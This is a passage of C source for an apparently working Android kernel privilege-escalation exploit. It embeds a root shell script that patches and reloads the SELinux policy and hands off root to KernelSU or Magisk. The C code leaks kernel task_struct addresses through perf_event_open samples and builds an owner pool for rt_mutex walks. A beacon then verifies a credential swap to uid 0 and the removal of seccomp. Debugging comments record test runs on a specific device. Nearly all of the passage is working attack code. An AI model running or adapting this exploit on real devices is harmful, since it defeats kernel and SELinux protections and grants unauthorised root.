      "if [ ! -x \"$KSUD\" ]; then\n"
      "  KSUD=$(find /data/app -path '*/com.kowx712.supermanager*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
      "fi\n"
      "if [ -z \"$KSUD\" ]; then KSUD=/data/local/tmp/ksud; fi\n"
      "if [ ! -x \"$KSUD\" ]; then KSUD=/data/adb/ksu/bin/ksud; fi\n"
      "echo \"[*] ksud=$KSUD\" >>\"$LOG\"\n"
      "echo \"[*] ksud_file=$(ls -l \"$KSUD\" 2>/dev/null)\" >>\"$LOG\"\n"
      "echo \"[*] uname=$(uname -r)\" >>\"$LOG\"\n"
      "if [ \"$(id -u)\" -ne 0 ]; then\n"
      "  echo '[!] temp su unavailable; aborting' >>\"$LOG\"\n"
      "  exit 1\n"
      "fi\n"
      /* the rename is atomic, so a failed read leaves the old dump in place */
      "echo \"# $(uname -r)\" >\"$HOME_DIR/.ghostlock_iomem.new\"\n"
      "if cat /proc/iomem >>\"$HOME_DIR/.ghostlock_iomem.new\" 2>/dev/null && grep -q 'System RAM' \"$HOME_DIR/.ghostlock_iomem.new\"; then\n"
      "  mv \"$HOME_DIR/.ghostlock_iomem.new\" \"$HOME_DIR/.ghostlock_iomem\"\n"
      "  chmod 644 \"$HOME_DIR/.ghostlock_iomem\" 2>/dev/null\n"
      "  echo \"[*] iomem cache: cached $(wc -c <\"$HOME_DIR/.ghostlock_iomem\") bytes\" >>\"$LOG\"\n"
      "else\n"
      "  rm -f \"$HOME_DIR/.ghostlock_iomem.new\"\n"
      "  echo '[!] iomem cache: /proc/iomem read failed' >>\"$LOG\"\n"
      "fi\n"
      "KVER=$(uname -r | cut -d. -f1-2)\n"
      "AVER=$(uname -r | grep -o 'android[0-9]*' | head -1)\n"
      "if [ -z \"$AVER\" ] || [ -z \"$KVER\" ]; then\n"
      "  echo '[!] cannot parse KMI from uname -r' >>\"$LOG\"\n"
      "  exit 1\n"
      "fi\n"
      "KMI=\"${AVER}-${KVER}\"\n"
      "# safe mode: disable all modules before exec ksud\n"
      "if [ \"$GHOSTLOCK_DISABLE_MODULES\" = \"1\" ]; then\n"
      "  echo \"[*] safe mode: disabling all modules under /data/adb/modules\" >>\"$LOG\"\n"
      "  n=0\n"
      "  for m in /data/adb/modules/*/; do\n"
      "    [ -d \"$m\" ] || continue\n"
      "    if touch \"${m}disable\" 2>/dev/null; then\n"
      "      n=$((n+1))\n"
      "      echo \"  disabled ${m}\" >>\"$LOG\"\n"
      "    fi\n"
      "  done\n"
      "  echo \"[*] safe mode: $n module(s) disabled\" >>\"$LOG\"\n"
      "fi\n"
      "# step 1: restore policy\n"
      "POLICY=$(mktemp \"$HOME_DIR/.ghostlock_policy.XXXXXX\") || {\n"
      "  echo '[!] cannot create policy dump' >>\"$LOG\"\n"
      "  exit 1\n"
      "}\n"
      "trap 'rm -f \"$POLICY\"' EXIT\n"
      "prepare_policy() {\n"
      "  cat /sys/fs/selinux/policy >\"$POLICY\" || return 1\n"
      "  HEADER=$(od -An -tx1 -N24 \"$POLICY\" | tr -d ' \\n')\n"
      "  case \"$HEADER\" in\n"
      "    8cff7cf9080000005345204c696e7578????????????????) ;;\n"
      "    *) echo '[!] invalid policy header'; return 1 ;;\n"
      "  esac\n"
      "  # Restore missing Android netlink flags: bits 30/31, byte 23.\n"
      "  CONFIG=$(od -An -tu1 -j23 -N1 \"$POLICY\") || return 1\n"
      "  [ -n \"$CONFIG\" ] || return 1\n"
      "  CONFIG=$(printf '\\\\0%%03o' \"$((CONFIG | 192))\") || return 1\n"
      "  printf '%%b' \"$CONFIG\" | dd of=\"$POLICY\" bs=1 seek=23 count=1 conv=notrunc\n"
      "}\n"
      "KSU_ALREADY=0\n"
      "if grep -q kernelsu /proc/modules 2>/dev/null; then\n"
      "  KSU_ALREADY=1\n"
      "fi\n"
      "FIXUP_RC=1\n"
      "# a reload unlabels running processes, init exits 127 on the stale SID\n"
      "for i in $(seq 1 10); do\n"
      "  echo \"[*] fixup: attempt $i\" >>\"$LOG\"\n"
      "  if ! prepare_policy >>\"$LOG\" 2>&1; then\n"
      "    sleep 2\n"
      "    continue\n"
      "  fi\n"
      "  load_policy \"$POLICY\" >>\"$LOG\" 2>&1 &\n"
      "  LPID=$!\n"
      "  (sleep 8; kill -9 $LPID 2>/dev/null) &\n"
      "  SPID=$!\n"
      "  wait $LPID 2>/dev/null\n"
      "  FIXUP_RC=$?\n"
      "  kill $SPID 2>/dev/null\n"
      "  if [ \"$FIXUP_RC\" -eq 0 ]; then\n"
      "    break\n"
      "  fi\n"
      "  sleep 2\n"
      "done\n"
      "echo \"[*] policy fixup rc=$FIXUP_RC\" >>\"$LOG\"\n"
      "if [ \"$FIXUP_RC\" -eq 0 ]; then\n"
      "# load_policy ok: the handoff depends on what this unit actually has.\n"
      "# GHOSTLOCK_HANDOFF=magisk -> MagiskSU single-session handoff (dace: 32-bit\n"
      "# userspace, no /system/bin/linker64, no KernelSU module for this kernel --\n"
      "# see work/dace-magisksu-handoff-plan.md).  Upstream structure is kept:\n"
      "# settle -> 'G' -> load_policy -> <handoff> -> restore enforce -> poll.\n"
      "# Anything new MUST stay after 'G' so the W1/W2 attack window is untouched.\n"
      "# Wrapped in a function so that a handoff failure RETURNS instead of\n"
      "# exiting: every path must reach the SELinux restore below.  (exit 1 used\n"
      "# to skip it, which on dace left the device permissive forever -> audit\n"
      "# flood -> watchdog kills system_server every 2-12 min.)\n"
      "do_handoff() {\n"
      "if [ \"$GHOSTLOCK_HANDOFF\" = \"magisk\" ]; then\n"
      "  MAGISK_BIN=\"$HOME_DIR/magisk\"\n"
      "  if [ ! -x \"$MAGISK_BIN\" ]; then\n"
      "    MAGISK_BIN=$(find /data/adb/magisk /data/local/tmp -maxdepth 1 -name magisk -type f 2>/dev/null | head -1)\n"
      "  fi\n"
      "  if [ ! -x \"$MAGISK_BIN\" ]; then\n"
      "    echo '[!] magisk binary missing; cannot handoff' >>\"$LOG\"\n"
      "    return 1\n"
      "  fi\n"
      "  echo \"[*] magisk=$MAGISK_BIN\" >>\"$LOG\"\n"
      "  # magisk dispatches applets by argv[0]; --daemon manually starts magiskd.\n"
      "  \"$MAGISK_BIN\" --daemon >>\"$LOG\" 2>&1\n"
      "  echo \"[*] magisk --daemon rc=$?\" >>\"$LOG\"\n"
      "  MAGISK_READY=0\n"
      "  for i in $(seq 1 50); do\n"
      "    if \"$MAGISK_BIN\" -V >/dev/null 2>&1; then MAGISK_READY=1; break; fi\n"
      "    sleep 0.1\n"
      "  done\n"
      "  if [ \"$MAGISK_READY\" -ne 1 ]; then\n"
      "    echo '[!] magisk handoff failed' >>\"$LOG\"\n"
      "    return 1\n"
      "  fi\n"
      "  echo '[+] magisk handoff ready' >>\"$LOG\"\n"
      "elif [ \"$KSU_ALREADY\" -eq 1 ]; then\n"
      "  echo '[+] kernelsu already loaded; no late-load' >>\"$LOG\"\n"
      "else\n"
      "  if [ ! -x \"$KSUD\" ]; then\n"
      "    echo '[!] ksud missing; cannot late-load' >>\"$LOG\"\n"
      "    return 1\n"
      "  fi\n"
      "  echo \"[*] late-load kmi=$KMI as uid=$(id -u)\" >>\"$LOG\"\n"
      "  chmod 755 \"$KSUD\" 2>/dev/null\n"
      "  \"$KSUD\" late-load --kmi \"$KMI\" --allow-shell >>\"$LOG\" 2>&1\n"
      "  echo \"[*] late-load exit=$?\" >>\"$LOG\"\n"
      "  KSU_READY=0\n"
      "  for i in $(seq 1 50); do\n"
      "    if grep -q kernelsu /proc/modules 2>/dev/null; then KSU_READY=1; break; fi\n"
      "    sleep 0.1\n"
      "  done\n"
      "  if [ \"$KSU_READY\" -ne 1 ]; then\n"
      "    echo '[!] KernelSU module not loaded' >>\"$LOG\"\n"
      "    return 1\n"
      "  fi\n"
      "  echo '[+] KernelSU module loaded' >>\"$LOG\"\n"
      "fi\n"
      "}\n"
      "do_handoff\n"
      "HANDOFF_RC=$?\n"
      "if [ \"$HANDOFF_RC\" -ne 0 ]; then\n"
      "  echo \"[!] handoff failed (rc=$HANDOFF_RC); continuing to the restore\" >>\"$LOG\"\n"
      "fi\n"
      "else\n"
      "  echo '[!] policy fixup failed; restoring enforce anyway' >>\"$LOG\"\n"
      "fi\n"
      "# ---- SELinux restore: ALWAYS, on every path ----------------------------\n"
      /* Labels FIRST, and from the device side.  This script runs as root on
       * the device, so it needs nothing from the host -- which is the point:
       * the payload's own artefacts (su, glroot.sock, glroot.info) are created
       * by a kernel-domain task and land as u:object_r:unlabeled:s0.  That is
       * only fixable while SELinux is still permissive, and if it is skipped
       * the root channel is dead the moment enforcing comes back (measured
       * 2026-10-03 01:38 and 03:3x: su and glroot.info relabelled by an earlier
       * pass, glroot.sock still unlabeled -> the host's su wrapper fails with
       * "connect .../glroot.sock: Permission denied").  The socket is created
       * shortly before this point, hence the settle. */
      /* /persist is deliberately EXCLUDED from restorecon.  Relabelling it is an
       * irreversible write to a partition that holds factory calibration (sensors,
       * WiFi/BT MACs).  The only symptom restorecon ever fixed here was
       * bt_config.conf, which lives in /data/misc/bluetooth -- it does not need
       * /persist.  Do not add it back.  (Steve, 2026-10-05) */
      "sleep 1; restorecon -R /data/local/tmp /data/misc /data/system 2>/dev/null\n"
      "# The W1 store leaves enforce=0 AND checkreqprot!=0 (plus a stale\n"
      "# policycap), and on dace that combination is not cosmetic: audit flood ->\n"
      "# logd/auditd saturation -> system_server watchdog restarts every 2-12 min\n"
      "# -> unlabeled inodes for every new file.  Restoring is the ONE step that\n"
      "# must never be skipped, so it lives outside the fixup/handoff branches.\n"
      "for i in $(seq 1 20); do\n"
      "  E=$(cat /sys/fs/selinux/enforce 2>/dev/null)\n"
      "  C=$(cat /sys/fs/selinux/checkreqprot 2>/dev/null)\n"
      "  [ -z \"$C\" ] && C=0\n"
      "  if [ \"$E\" = \"1\" ] && [ \"$C\" = \"0\" ]; then break; fi\n"
      "  [ \"$E\" != \"1\" ] && echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
      "  [ \"$C\" != \"0\" ] && echo 0 > /sys/fs/selinux/checkreqprot 2>/dev/null\n"
      "  sleep 0.5\n"
      "done\n"
      "echo \"[*] restore: enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) \"\n"
      "     \"checkreqprot=$(cat /sys/fs/selinux/checkreqprot 2>/dev/null)\" >>\"$LOG\"\n"
      "exit 0\n",
      g_home_dir, g_ksu_log_path);
  if (n < 0 || n >= (int)sizeof(script)) {
    pr_warning("root script too long\n");
    close(sfd);
    return;
  }
  if (write(sfd, script, (size_t)n) != n) {
    pr_warning("write root script failed errno=%d\n", errno);
  }
  close(sfd);
  chmod(g_root_script_path, 0755);
}

static int kernelsu_module_loaded(void) {
  FILE *modules = fopen("/proc/modules", "r");
  if (!modules) return 0;

  char line[256];
  int loaded = 0;
  while (fgets(line, sizeof(line), modules)) {
    char name[64];
    if (sscanf(line, "%63s", name) == 1 && strcmp(name, "kernelsu") == 0) {
      loaded = 1;
      break;
    }
  }
  fclose(modules);
  return loaded;
}

/* ------------------------------------------------------------------------
 * FAULT REPORTER.
 *
 * Android produces no tombstone for a binary started over adb, so a userspace
 * SIGSEGV in this program reports exactly one word ("Segmentation fault") and
 * nothing else -- which is how the owner pool of gl_dace98 died on its first
 * hardware run: five perf leaks, then silence, no indication of where.  Catch
 * the fault here and print the pc/fp/lr out of the signal context, so the
 * failing instruction can be found in one objdump instead of one rebuild per
 * guess.
 * ------------------------------------------------------------------------ */
static void gl_fault_handler(int sig, siginfo_t *si, void *uc) {
  char buf[320];
  ucontext_t *u = (ucontext_t *)uc;
  unsigned long pc = 0, lr = 0, fp = 0, sp = 0;
#if defined(__aarch64__)
  pc = (unsigned long)u->uc_mcontext.pc;
  lr = (unsigned long)u->uc_mcontext.regs[30];
  fp = (unsigned long)u->uc_mcontext.regs[29];
  sp = (unsigned long)u->uc_mcontext.sp;
#endif
  int n = snprintf(buf, sizeof(buf),
                   "\n[!] FAULT sig=%d addr=%p pc=%lx lr=%lx fp=%lx sp=%lx\n",
                   sig, si ? si->si_addr : NULL, pc, lr, fp, sp);
  if (n > 0) {
    (void)!write(2, buf, (size_t)n);
  }
  /* Register + stack window.
   *
   * The one-line version above was not enough to place the app-domain crash
   * (2026-10-03: pc=0, lr inside select_offsets) -- `pc=0` means a call through
   * a null pointer, and the register that held it is exactly what is missing.
   * Dump x0..x30 and the first words of the stack so the next run can be read
   * instead of guessed. */
#if defined(__aarch64__)
  {
    char rbuf[640];
    int rn = snprintf(rbuf, sizeof(rbuf), "[!]  x0..x7 :");
    for (int i = 0; i < 8; i++)
      rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, " %016lx",
                     (unsigned long)u->uc_mcontext.regs[i]);
    rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, "\n[!]  x8..x15:");
    for (int i = 8; i < 16; i++)
      rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, " %016lx",
                     (unsigned long)u->uc_mcontext.regs[i]);
    rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, "\n[!]  x16..x23:");
    for (int i = 16; i < 24; i++)
      rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, " %016lx",
                     (unsigned long)u->uc_mcontext.regs[i]);
    rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, "\n[!]  x24..x30:");
    for (int i = 24; i < 31; i++)
      rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn, " %016lx",
                     (unsigned long)u->uc_mcontext.regs[i]);
    rn += snprintf(rbuf + rn, sizeof(rbuf) - (size_t)rn,
                   "\n[!]  sp=%016lx pstate=%08x\n", (unsigned long)u->uc_mcontext.sp,
                   (unsigned)u->uc_mcontext.pstate);
    if (rn > 0) (void)!write(2, rbuf, (size_t)rn);

    const unsigned long *st = (const unsigned long *)u->uc_mcontext.sp;
    char sbuf[400];
    int sn = snprintf(sbuf, sizeof(sbuf), "[!]  stack:");
    for (int i = 0; i < 16 && sn < (int)sizeof(sbuf) - 24; i++)
      sn += snprintf(sbuf + sn, sizeof(sbuf) - (size_t)sn, " %016lx", st[i]);
    sn += snprintf(sbuf + sn, sizeof(sbuf) - (size_t)sn, "\n");
    if (sn > 0) (void)!write(2, sbuf, (size_t)sn);
  }
#endif
  _exit(139);
}

static void gl_install_fault_handler(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = gl_fault_handler;
  sa.sa_flags = SA_SIGINFO | SA_RESETHAND;
  sigaction(SIGSEGV, &sa, NULL);
  sigaction(SIGBUS, &sa, NULL);
  sigaction(SIGABRT, &sa, NULL);
}

/* Find a task through perf sample records. */
/* ------------------------------------------------------------------------
 * Owner pool: one real task_struct per walk.
 * perf_find_task() leaks the CALLING task's task_struct, so a thread that calls
 * it obtains its own.  Spawn a few, strictly one at a time (the perf/leak trick
 * is not built for concurrency), record each address, and park them: the task
 * must stay alive or its address stops being a valid lock owner.
 * ------------------------------------------------------------------------ */
#define GL_OWNER_LEAKS 4
#define GL_OWNER_LEAKS_MAX 6
static volatile int g_owner_thread_done;

static void *gl_owner_leaker(void *arg) {
  uintptr_t t = perf_find_task();
  if (t) g_owner_pool[g_owner_count] = t;
  __sync_synchronize();
  g_owner_thread_done = 1;
  for (;;) pause();            /* stay alive: the address must keep being valid */
  return NULL;
}

static void gl_build_owner_pool(void) {
  /* Opt-in.  gl_dace98 shipped this on by default and it segfaulted the very
   * first time it ran on hardware (five perf leaks, then SIGSEGV before the
   * pool was even printed), so the proven gl_dace97 behaviour -- no pool,
   * explicit owners per stage -- stays the default until the pool is fixed.
   * GHOSTLOCK_OWNER_POOL=1 enables it, GHOSTLOCK_LEAKS=<n> sizes it. */
  {
    const char *e = getenv("GHOSTLOCK_OWNER_POOL");
    if (!(e && *e && strcmp(e, "0") != 0)) {
      pr_info("owner pool: disabled (GHOSTLOCK_OWNER_POOL=1 to enable)\n");
      return;
    }
  }
  int leaks = GL_OWNER_LEAKS;
  {
    const char *e = getenv("GHOSTLOCK_LEAKS");
    if (e && *e) {
      int v = atoi(e);
      if (v >= 0 && v <= GL_OWNER_LEAKS_MAX) leaks = v;
    }
  }
  g_owner_count = 0;
  /* A failed leak leaves its slot UNWRITTEN (gl_owner_leaker only stores when
   * perf_find_task() returns non-zero), so the slot can still hold the
   * PREVIOUS pool's address -- which the "leak failed" test below then reads as
   * a success.  Clear the array so a failed leak is visibly 0. */
  memset(g_owner_pool, 0, sizeof(g_owner_pool));
  /* Restart owner CONSUMPTION for this pool, not just its contents.
   *
   * util.c hands out owners as g_owner_pool[g_walk_seq % g_owner_count] and
   * g_walk_seq only ever grows.  A pool is rebuilt before each W2 stage, so
   * without this reset a rebuilt pool is consumed from wherever the PREVIOUS
   * pool left off: the fresh slots at the front are skipped and the rotation
   * runs straight into the tail -- which is exactly where init_task sits.
   * Measured 2026-10-03 15:44 (run6 payload.log): two rebuilds both listed
   * owner[4]=0xffffff8002bc26c0 (init_task) and the rotation handed W3 an
   * already-walked owner; the walk then died at
   * rt_mutex_adjust_prio_chain+0xfa8 -- the failure the wear app documented on
   * 2026-09-30 ("ask for enough tasks that W2's two walks and W3's one each get
   * an untouched owner").  The leaked tasks themselves are fresh on every
   * rebuild (run6: rebuild 2 = 0x...c21200/0x...c20000/0x...3e966c00/0x...3e963600,
   * rebuild 3 = 0x...677bb600/0x...677b8000/0x...677bc800/0x...677bda00), so
   * restarting at index 0 is safe. */
  g_walk_seq = 0;
  for (int i = 0; i < leaks; i++) {
    pthread_t th;
    g_owner_thread_done = 0;
    if (pthread_create(&th, NULL, gl_owner_leaker, NULL) != 0) break;
    pthread_detach(th);
    for (int w = 0; w < 400 && !g_owner_thread_done; w++) usleep(20000);
    if (!g_owner_thread_done) break;
    if (!g_owner_pool[g_owner_count]) continue;   /* leak failed, try another */
    g_owner_count++;
  }
  if (g_leaked_current && g_owner_count < 8) {
    g_owner_pool[g_owner_count++] = g_leaked_current;
  }
  /* init_task is a LAST RESORT, not a filler.
   *
   * It used to be appended whenever the pool was not full, which parked it in
   * the rotation permanently -- and a walk through init_task's tree is the
   * other documented route to rt_mutex_adjust_prio_chain+0xfa8.  Only fall back
   * to it when nothing at all could be leaked, i.e. before W1 has made the
   * policy permissive and perf_event_open is still denied in the app domain.
   * As soon as one real task is in the pool, keep init_task OUT of the rotation. */
  if (g_owner_count == 0) {
    g_owner_pool[g_owner_count++] = (uintptr_t)SLIDE_INIT_TASK;
    pr_warning("owner pool: nothing leaked -- falling back to init_task\n");
  }
  /* DEDUP -- this is the +0xfa8 fix.
   *
   * perf_find_task() can hand the SAME task to more than one leaker (measured
   * 2026-10-10 00:39, afu-1010_003950: a rebuilt pool printed
   * owner[0]==owner[1]==owner[2]==0xffffff8030a4d980).  util.c consumes the
   * pool by INDEX (g_owner_pool[g_walk_seq % g_owner_count] and the lane one
   * past it), so a duplicate address means two walks are handed one
   * task_struct -- and the SECOND walk to use it dies at
   * rt_mutex_adjust_prio_chain+0xfa8 chasing the first walk's stale waiter
   * (exactly the wall the deepest shot of the 00:03 batch hit).  Keep the
   * FIRST occurrence of each address so every surviving slot is distinct. */
  {
    int n = 0;
    for (int i = 0; i < g_owner_count; i++) {
      int dup = 0;
      for (int j = 0; j < n; j++) {
        if (g_owner_pool[j] == g_owner_pool[i]) { dup = 1; break; }
      }
      if (!dup) g_owner_pool[n++] = g_owner_pool[i];
    }
    if (n != g_owner_count)
      pr_warning("owner pool: dropped %d duplicate task(s)\n",
                 g_owner_count - n);
    g_owner_count = n;
  }
  pr_info("owner pool: %d tasks\n", g_owner_count);
  for (int i = 0; i < g_owner_count; i++)
    pr_info("  owner[%d]=0x%016zx\n", i, (size_t)g_owner_pool[i]);
}

uintptr_t perf_find_task(void) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 5000;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = (1ULL << 32) - 1;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;

  errno = 0;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
  if (fd < 0) {
    pr_warning("perf_event_open failed errno=%d\n", errno);
    return 0;
  }
  size_t msz = 4096 * (1 + 32);
  void *buf = mmap(NULL, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (buf == MAP_FAILED) {
    pr_warning("perf mmap failed errno=%d\n", errno);
    close(fd);
    return 0;
  }
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (volatile int i = 0; i < 500000; i++) syscall(__NR_getpid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  struct perf_event_mmap_page *hdr = buf;
  uint64_t head = hdr->data_head;
  __sync_synchronize();
  char *base = (char *)buf + 4096;
  size_t dsz = 4096 * 32;
  uint64_t pos = hdr->data_tail;
  uintptr_t cands[1024]; int nc = 0;
  while (pos < head && nc < 1024) {
    struct perf_event_header *ev = (void *)(base + (pos % dsz));
    if (ev->size == 0) break;
    if (ev->type == PERF_RECORD_SAMPLE) {
      char *p = (char *)ev + sizeof(*ev);
      p += 8; /* skip IP */
      uint64_t abi = *(uint64_t *)p; p += 8;
      if (abi == 1 || abi == 2) {
        uint64_t *regs = (uint64_t *)p;
        for (int i = 0; i < 32 && nc < 1024; i++) {
          uint64_t v = regs[i];
          /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
          v |= 0x0fULL << 56;
          if (in_direct_map(v))
            cands[nc++] = v;
        }
      }
    }
    pos += ev->size;
  }
  hdr->data_tail = head; munmap(buf, msz); close(fd);
  if (!nc) return 0;
  uintptr_t best = 0; int best_cnt = 0; int skipped = 0;
  uintptr_t itl = (uintptr_t)SLIDE_INIT_TASK;
  for (int i = 0; i < nc; i++) {
    uintptr_t v = cands[i];
    /* REJECT the kernel-image population BEFORE voting.
     *
     * A kernel STATIC sits at a fixed address and is loaded into several
     * registers on every syscall, so it collects far more votes than `current`
     * (which an arm64 syscall path materialises into ONE register per sample).
     * Measured 2026-10-04 21:4x: three chain rounds in a row returned
     * init_task+6..27 MB, i.e. inside the kernel image, and W2 never even
     * started -- the parent's plausibility gate then refused each one.  Real
     * task_structs come from the slab far above (measured +733 MB and +916 MB
     * on this unit), so anything within 512 MB of init_task's linear alias is
     * dropped here, exactly like the parent's gate does.  If that leaves
     * nothing, the leak honestly fails instead of feeding the stage a static. */
    if (v >= itl - 0x20000000UL && v <= itl + 0x20000000UL) { skipped++; continue; }
    int cnt = 0;
    for (int j = 0; j < nc; j++) if (cands[j] == v) cnt++;
    if (cnt > best_cnt) { best_cnt = cnt; best = v; }
  }
  pr_info("perf task: 0x%016zx (%d/%d votes, %d candidates near init_task "
          "discarded)\n", best, best_cnt, nc, skipped);
  return best;
}

struct child_pipes { int task_r, task_w, cmd_r, cmd_w, uid_r, uid_w; };

/* rooted exits kfree the static init_cred (w2 stores it with no
 * get_cred). park forever, oom_score_adj -1000 so lmkd skips us. */
/* Live uid beacon.  Once the cred swap lands, the child stops servicing the
 * command pipe -- which is exactly what "the write worked" looks like from
 * the parent's side, so a poke-based read can report the *pre-swap* uid (or
 * nothing at all).  Publishing the live uid to a file every 200 ms means the
 * real state is readable from outside the process no matter what the child's
 * main thread ends up doing.  (GHOSTLOCK_UID_BEACON=/path overrides.) */
/* Resolve the beacon path.  "1" means "put it next to the other payload
 * artefacts" ($GHOSTLOCK_HOME), so a recipe can enable the beacon without
 * knowing the device's app dir. */
static const char *beacon_path(void) {
  static char buf[512];
  const char *p = getenv("GHOSTLOCK_UID_BEACON");
  if (!p || !*p) return NULL;
  if (strcmp(p, "1") == 0) {
    const char *home = getenv("GHOSTLOCK_HOME");
    if (!home || !*home) return NULL;
    snprintf(buf, sizeof buf, "%s/uid_beacon", home);
    return buf;
  }
  return p;
}

/* This process's own seccomp state.
 *
 * Only the CHILD can be trusted for this after W2: the swap gives it uid 0 in
 * the kernel domain, and from then on the parent fails ptrace_may_access() on
 * /proc/<child>/status (different uid, and SELinux permissivity does not waive
 * that DAC/uid check).  The child reading its OWN status always works. */
static int self_seccomp_state(int *mode, int *filters) {
  *mode = -1;
  *filters = -1;
  FILE *f = fopen("/proc/self/status", "re");
  if (!f) return 0;
  char line[256];
  while (fgets(line, sizeof line, f)) {
    if (!strncmp(line, "Seccomp:", 8)) *mode = atoi(line + 8);
    else if (!strncmp(line, "Seccomp_filters:", 16)) *filters = atoi(line + 16);
  }
  fclose(f);
  return *mode >= 0;
}

/* Pull uid + seccomp out of /proc/<pid>/status.
 *
 * WHY THIS EXISTS INSTEAD OF /proc/self/status: the beacon runs as a separate
 * THREAD, and on Linux every thread has its own task_struct -- `cred` and
 * `seccomp` are PER-TASK, not per-process.  W2/W3 write to `child_task`, which
 * is the child's MAIN thread (the thread-group leader, so its tid == pid).
 * A pthread's own /proc/self/status therefore describes a task the exploit
 * never touches: it reads uid=10089 / seccomp=2 for the whole run, even on a
 * perfect one.  Measured 2026-10-03 22:25 (bench-2026-10-03_222522):
 * `W3 beacon line after 1s: uid=10089 ... seccomp=2` while the parent had just
 * printed `W2: both stores on the target (cred=1 real_cred=1)`.
 *
 * That also means the earlier reading of the beacon -- "three attempts, always
 * seccomp=2, so W3 provably never lands" (round115 section 4) -- was measuring
 * the WRONG TASK and must be retracted.  /proc/<getpid()>/status is the leader,
 * i.e. exactly child_task.
 *
 * Reading the leader's status needs ptrace_may_access(READ) to pass, which is a
 * uid comparison.  Before W2 the beacon thread and the leader are the same uid
 * (10089) so it reads fine; AFTER a successful W2 the leader is uid 0 and the
 * beacon thread is still 10089, so the read fails -- and that failure is itself
 * the positive evidence that the cred swap landed. */
static int proc_status_of(pid_t pid, int *uid, int *smode, int *sfilters,
                          int *err_out) {
  char path[64];
  snprintf(path, sizeof path, "/proc/%d/status", (int)pid);
  *uid = -1;
  *smode = -1;
  *sfilters = -1;
  if (err_out) *err_out = 0;
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    if (err_out) *err_out = errno;
    return 0;
  }
  char buf[4096];
  ssize_t n = read(fd, buf, sizeof buf - 1);
  close(fd);
  if (n <= 0) {
    if (err_out) *err_out = n < 0 ? errno : EIO;
    return 0;
  }
  buf[n] = 0;
  char *p;
  if ((p = strstr(buf, "Uid:"))) *uid = atoi(p + 4);
  if ((p = strstr(buf, "Seccomp:"))) *smode = atoi(p + 8);
  if ((p = strstr(buf, "Seccomp_filters:"))) *sfilters = atoi(p + 16);
  return 1;
}

/* Read `/proc/<pid>/comm`.  With pid == getpid() this is the LEADER's comm --
 * which is the one the exploit writes when aiming at task+COMM_OFF.  The audit
 * of this file's judges found that the previous self_comm() read the BEACON
 * THREAD's comm (a different task_struct), so "comm unchanged" proved nothing
 * about the leader's comm slot. */
static void proc_comm_of(pid_t pid, char *out, size_t n) {
  out[0] = 0;
  char path[64];
  snprintf(path, sizeof path, "/proc/%d/comm", (int)pid);
  FILE *f = fopen(path, "re");
  if (!f) return;
  if (fgets(out, (int)n, f)) {
    size_t l = strlen(out);
    while (l && (out[l - 1] == '\n' || out[l - 1] == '\r')) out[--l] = 0;
  }
  fclose(f);
}

static void *uid_beacon(void *arg) {
  (void)arg;
  /* OFF unless explicitly requested.  Regression note (2026-09-29): this
   * thread was added unconditionally and does open(O_TRUNC)+write+close on an
   * f2fs file every 200 ms for the whole run.  fops.c explicitly warns that
   * deep syscalls -- writeback in particular -- reach far below the frame
   * that holds the stamped waiter, and this lands right in the route window.
   * Later runs showed the route failing far more often than the ~70% seen
   * before the beacon existed, so the beacon is now opt-in.
   *
   * WRITE ONLY WHEN THE OBSERVED STATE CHANGES (2026-10-03).  The reason to
   * enable it now is the W3 verdict: the child stops servicing the command
   * pipe the moment it is rooted, so the parent's pipe probe can never report
   * a post-W2 result (see verify_child_seccomp_beacon()).  The signal we need
   * is the seccomp 2 -> 0 transition, which happens ONCE, so on-change writing
   * costs two or three tiny writes for the whole run instead of one every
   * 200 ms -- i.e. essentially the perturbation profile of the original
   * (disabled) beacon while still carrying the answer. */
  const char *path = beacon_path();
  if (!path) return NULL;
  /* THE BEACON MUST SAY WHICH BOOT IT BELONGS TO.
   *
   * Root is per-boot; this FILE is not.  It lives in the publish dir
   * (/data/local/tmp or the app's device-protected files dir), neither of which
   * is wiped at reboot, so a beacon written by an earlier boot survives and
   * keeps asserting lead_uid=0 on a device that has no root left at all.
   * Measured 2026-10-08 14:42 by the companion app: it reported
   *     "root-probe: ROOTED (rooted=true) -- beacon(tmp): lead_uid=0"
   * while /data/local/tmp/su did not exist, no payload process was running and
   * the file channel did not answer -- the beacon was four days old.  One field
   * fixes it: the kernel's boot id, which the app reads back from
   * /proc/sys/kernel/random/boot_id and compares.  When it cannot be read we
   * publish "-", which the app treats as untrusted (never as a match). */
  char boot_id[64];
  boot_id[0] = 0;
  {
    FILE *bf = fopen("/proc/sys/kernel/random/boot_id", "re");
    if (bf) {
      if (fgets(boot_id, sizeof boot_id, bf)) {
        char *nl = strchr(boot_id, '\n');
        if (nl) *nl = 0;
      }
      fclose(bf);
    }
  }
  char last[512];
  last[0] = 0;
  for (;;) {
    int smode = -1, sfilters = -1;
    self_seccomp_state(&smode, &sfilters);
    /* BOTH comms, because they are different tasks: the LEADER's comm is the
     * slot the exploit writes when aiming at task+COMM_OFF, while this thread's
     * own comm is a control.  (The judge audit found the old single `comm=`
     * field was the thread's, which made "comm unchanged" meaningless as
     * evidence about the write.) */
